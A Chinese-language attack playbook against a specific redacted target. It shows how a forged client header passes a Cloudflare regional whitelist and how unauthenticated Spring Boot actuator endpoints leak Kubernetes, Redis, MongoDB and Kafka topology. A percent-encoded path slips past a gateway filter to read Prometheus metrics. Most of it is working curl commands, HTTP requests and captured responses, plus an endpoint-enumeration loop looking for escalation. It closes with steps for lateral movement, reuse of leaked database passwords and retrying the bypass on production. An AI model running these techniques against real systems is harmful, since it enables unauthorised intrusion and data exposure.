# 边缘地区白名单可被伪造客户端头穿过 → Spring Boot Actuator 未鉴权泄露测试集群内网拓扑

## 结论与适用面
两类缺陷叠加：
1. 边缘（Cloudflare）按地区/来源做白名单，但白名单判定读的是客户端可控的请求头 `check_agent: app_traffic`（该头由移动端 App 流量携带，可从 App 包/抓包/JS bundle 取得）。伪造该头即匿名过闸。
2. 过闸后 Spring Boot 3 的 actuator 完全未鉴权：`/actuator`、`/actuator/health` 匿名 200，
   `health` 带 details，泄露 K8s Pod/节点坐标 + 中间件拓扑；
   网关侧的 gateway-lib 防读过滤器只对原始未解码 URI 做 `contains("/actuator")` 判断，
   在任一匿名白名单路由前缀上做单次百分号编码即可穿过去读 `prometheus` 全量指标。

收益：内网横向精确坐标（Pod 段、节点段、Redis/Mongo 集群域名与端口、Kafka topic、微服务命名规律），
属非预期信息泄露（medium），本身不能 RCE —— 必须做端点穷举确认能否升级。

## 前置条件
- 能直连目标域名 443；`curl --noproxy '*'`（平台代理会改写/归一化，造成假阴性）。
- 已知 `check_agent` 头的正确值（本例 `app_traffic`）。缺失时边缘返回 403，不代表站点不可达。
- 目标为 Spring Boot 3.x，`management.endpoint.health.show-details != never`。
- 编码绕过需要存在匿名可访问的网关路由前缀（本例 `/v1/news`）。

## 复现步骤

### 0) 阴性基线：确认是边缘地区白名单
```http
GET /actuator/health HTTP/2
Host: <target>
```
```http
HTTP/2 403
content-type: text/plain
server: cloudflare

pls use vpn to access
```
body 仅 21 字节 → 边缘静态拒绝，非应用逻辑。

### 1) 伪造客户端流量头过闸，拿 actuator 索引与上游坐标
```http
GET /actuator HTTP/2
Host: <target>
check_agent: app_traffic
```
```http
HTTP/2 200
content-type: application/vnd.spring-boot.actuator.v3+json
x-upstream-service: default-gateway-app-80
x-upstream-addr: 10.9.137.86:8080

{"_links":{"self":{...},"health":{...},"health-path":{...}}}
```
`v3+json` = Spring Boot 3；`x-upstream-*` 响应头额外白送上游服务名与内网 IP:Port。

### 2) health：一次读全 K8s / DB / Redis / Kafka
```http
GET /actuator/health HTTP/2
Host: <target>
check_agent: app_traffic
```
```json
{"status":"UP","components":{
  "kubernetes":{"status":"UP","details":{
    "nodeName":"ip-10-9-134-187.ap-northeast-1.compute.internal",
    "podIp":"10.9.137.86","hostIp":"10.9.134.187",
    "namespace":"default","podName":"gateway-app-5cbbb8587b-9bg2w",
    "serviceAccount":"default","inside":true}},
  "db":{"status":"UP","details":{"database":"MySQL"}},
  "redis":{"status":"UP","details":{"cluster_size":3,"slots_up":16384}},
  "binders":{"kafka-common-binder":{"details":{
    "topicsInUse":["API_STATISTICS","USER_IP_PARSE","USER_TOKEN_INVALID_BEFORE","RISK_OBJ_DISALLOWED_BEHAVIOR"],
    "listenerContainers":[{"groupId":"gateway-app-..."}]}}}
}}
```
要点：
- `nodeName` 的 `ip-10-9-134-187...compute.internal` 直接给出宿主节点 IP 与云区域；
- `podIp`(10.9.137.x) 与 `hostIp`(10.9.134.x) 不同段 → Pod 网段 + 节点网段双坐标；
- `podName` 前缀即 Deployment 名，可推同集群其它微服务命名；
- `topicsInUse` 暴露业务 Kafka 主题（统计、IP 解析、token 失效、风控行为）。

### 3) 匿名路由前缀 + 单次百分号编码，绕过 gateway-lib 防读过滤器读 prometheus
```bash
curl -sS --noproxy '*' --path-as-is -H 'check_agent: app_traffic' \
     "https://<target>/v1/news/actuator/prometheus" -o raw.txt
# raw.txt = {"code":499,"msg":"Illegal request."}   ← 应用层过滤器拦截（业务码 499，不是 HTTP 499）

curl -sS --noproxy '*' --path-as-is -H 'check_agent: app_traffic' \
     "https://<target>/v1/news/%61ctuator/prometheus" -o prom.txt
wc -c prom.txt      # 2,041,215 B
```
从指标里挖拓扑：
```bash
grep -oE 'remote="[^"]+"'         prom.txt | sort -u   # ElastiCache Redis host:6379
grep -oE 'server_address="[^"]+"' prom.txt | sort -u   # Mongo Atlas shard:27016
grep -oE 'uri="/[^"]+"'           prom.txt | sort -u   # 内部路由清单
grep -oE '(pod|namespace)="[^"]+"' prom.txt | sort -u
```
实测泄露形态（已脱敏）：
- Redis：`noah-test-redis-spots-000{1,2,3}-00{1,2,3}.noah-test-redis-spots.<id>.apne1.cache.amazonaws.com/10.9.x.x:6379` 共 9 节点 → 集群模式 3 分片 × 1 主 2 从。
- MongoDB：`noahex-test-shard-0{0,1,2}-0{0,1,2}.<id>.mongodb.net:27016` 共 9 入口 → Atlas 3 分片 × 3 节点。
- Atlas 域名仅给出集群坐标，不等于可直连（受 Atlas IP ACL 限制），别当弱口令入口直接打。

### 4) 端点穷举：判定能否升级（必做）
```bash
for p in env configprops beans heapdump mappings gateway/routes refresh shutdown sessions; do
  printf '%-16s ' "$p"
  curl -s --noproxy '*' --path-as-is -H 'check_agent: app_traffic' \
       -o /dev/null -w '%{http_code} %{size_download}\n' "https://<target>/v1/news/%61ctuator/$p"
done
```
本例全部 404，且 404 body 是下游应用自身格式（`"path":"/%61ctuator/env"`），
说明过滤已越过、确实没有该端点 →
**无 `gateway/routes` + `refresh` ⇒ CVE-2022-22947 不适用**；无 `heapdump` ⇒ 无法导堆取凭据。
根路径 `/actuator/{prometheus,info,env,...}` 同样 404，说明直连根路径只挂 health 系列。

## 判据
- 无头 403 + 极短 text/plain + server: cloudflare → 边缘地区白名单存在。
- 加 `check_agent` 头后 200 + `application/vnd.spring-boot.actuator.v3+json` → 过闸且 actuator 未鉴权。
- `/actuator/health` 200 且 `components.kubernetes.details.podIp` 有值 → 成立并拿到坐标；只有 `{"status":"UP"}` → 收益为零。
- 字面路径回业务码 499、编码路径回指标文本（MB 级）→ 防读过滤器绕过成立（两者都必须是 HTTP 200，业务码才算数）。
- 编码后仍 499 → 客户端归一化（没带 --path-as-is）或过滤器先 decode 再判断，手法无效。

## 失败/误判常见原因
- 打的是 CDN 边缘而非源站：看 server/cf-ray/x-upstream-*；用同域其它子域做对照。
- 头名对但值错：403 依旧；值通常形如 `app_traffic` / `app`，从 App 包 strings 或抓包取。
- 只发一次就收工：多次请求可落到不同 Pod（不同 podIp/nodeName），值得循环 20–30 次枚举副本。
- 把 SPA/Next 兜底 200 当命中：必须校验 content-type 与正文结构。
- `%2561` 双编码通常 404（下游只解码一次），用单次 `%61`。
- 业务码 499 被误读成 HTTP 499：看 body 里的 `{"code":499,...}`，HTTP 状态其实是 200。

## 后续可做的事
1. 把 podIp/hostIp 网段与 x-upstream-addr 登记为资产坐标，规划同 VPC 探测。
2. 用 Deployment 命名规律在集群 DNS/服务发现里找同族服务（-app、-api、-admin 等），逐个试 actuator。
3. Redis cluster_size=3 / Mongo 3 分片 3 节点 / Kafka topic 名 → 结合已有凭据（如泄漏的 DB 口令）做非预期访问验证。
4. 同族入口逐个打：同一 gateway-app 常绑多个域名/多套环境，测试集群的绕过前提（头名/前缀）往往在生产同样成立。